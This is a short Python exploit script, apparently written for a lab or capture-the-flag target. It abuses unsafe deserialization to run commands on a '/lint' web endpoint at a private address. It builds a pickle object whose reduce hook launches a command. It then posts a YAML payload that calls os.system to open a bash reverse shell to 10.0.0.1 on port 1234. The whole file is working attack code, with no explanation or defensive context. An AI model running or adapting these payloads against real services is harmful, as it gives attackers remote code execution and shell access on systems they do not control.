#!/usr/bin/env nix-shell
#! nix-shell -i python3 -p python313Packages.requests python3 

import requests, pickle
# import yaml
import subprocess

class Payload(object):
    def __reduce__(self):
        return (subprocess.Popen,('ls',))

o = Payload()
p = pickle.dumps(o)
print(p)

# deserialized_data = yaml.dump(Payload()) # serializing data
# print(deserialized_data)

URL = "http://10.1.38.6:80/lint"

payload = """
!!python/object/new:os.system ["bash -c \"bash -i >& /dev/tcp/10.0.0.1/1234 0>&1\""]
"""

data = {
    "": "",
    "yaml_content": payload,
}


# print(payload)
req = requests.post(URL, json=data)

# req = requests.options(URL)

print(req.text)
